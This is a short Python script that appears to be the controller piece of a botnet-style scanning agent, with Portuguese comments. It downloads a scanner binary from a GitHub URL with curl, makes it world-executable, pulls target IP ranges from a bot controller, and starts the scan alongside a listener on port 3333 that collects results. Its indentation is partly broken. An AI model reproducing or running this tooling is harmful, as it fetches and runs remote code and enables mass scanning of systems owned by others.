import requests
import os , subprocess , time, threading , urllib3

from recv import  agent_bind
from bot import bot
from scan import execute_scan
from proc import proc

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)    #disable avisos 
 
url_scan='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'

def get_range():

 try:
  s =  open('/tmp/scan', 'r')
  print('scan  down ok')
    

 except:
   
  #if not down scan  down curl
  os.system(f'curl -o /tmp/scan -L {url_scan}')  
  os.chmod('/tmp/scan', 777)
  return 


 try:
      
  print('pegando a url onde eu vo abaixa os range de ips para o scan consumir')
  url_cidr =  bot()  #url and range exclusivo do bot que ta pegando na hora
  if '/'   in url_cidr:
 
     print('recv by ip/cidr not url')
     r = open('/tmp/range.txt', 'w')  #save range ip in range.txt 
     r.write(url_cidr + '\n')
     r.close()
  


      print('ip pra  scanear '  +  url_cidr)
#     return

     t1 = threading.Thread(target=execute_scan)
     t2 = threading.Thread(target=agent_bind)  #listen in port 3333  to recv ip  send by scan
     t1.start()
     t2.start()
     
     


 

 except Exception as e:
   print(e)

